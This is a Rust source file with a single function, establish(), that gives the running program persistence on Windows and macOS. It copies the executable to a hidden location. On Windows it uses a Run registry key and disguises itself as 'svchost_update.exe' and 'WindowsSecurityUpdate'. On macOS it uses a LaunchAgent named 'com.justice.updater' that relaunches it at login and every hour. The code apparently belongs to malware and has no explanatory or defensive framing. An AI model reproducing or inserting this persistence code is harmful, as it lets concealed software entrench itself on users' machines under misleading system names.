pub fn establish() {
    #[cfg(windows)]
    {
        use std::env;
        use std::fs;
        use winreg::enums::*;
        use winreg::RegKey;

        let appdata = env::var("APPDATA").unwrap_or_default();
        let target = format!("{}\\svchost_update.exe", appdata);
        let current = env::current_exe().unwrap_or_default();

        if current.to_string_lossy().to_string() != target {
            let _ = fs::copy(&current, &target);
        }

        let hkcu = RegKey::predef(HKEY_CURRENT_USER);
        if let Ok((startup, _)) = hkcu.create_subkey("Software\\Microsoft\\Windows\\CurrentVersion\\Run") {
            let _ = startup.set_value("WindowsSecurityUpdate", &target);
        }
    }

    #[cfg(target_os = "macos")]
    {
        use std::env;
        use std::fs;

        let home = dirs::home_dir().unwrap_or_default();
        let target = home.join("Library/LaunchAgents/com.justice.updater.plist");
        let current = env::current_exe().unwrap_or_default();

        let app_support = home.join("Library/Application Support/Justice");
        let _ = fs::create_dir_all(&app_support);
        let persistent = app_support.join("justice_updater");
        if current.to_string_lossy().to_string() != persistent.to_string_lossy().to_string() {
            let _ = fs::copy(&current, &persistent);
        }

        let plist = format!(
            r#"<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>Label</key>
    <string>com.justice.updater</string>
    <key>ProgramArguments</key>
    <array>
        <string>{}</string>
    </array>
    <key>RunAtLoad</key>
    <true/>
    <key>StartInterval</key>
    <integer>3600</integer>
</dict>
</plist>"#,
            persistent.to_string_lossy()
        );

        if let Some(parent) = target.parent() {
            let _ = fs::create_dir_all(parent);
        }
        let _ = fs::write(&target, plist);
    }
}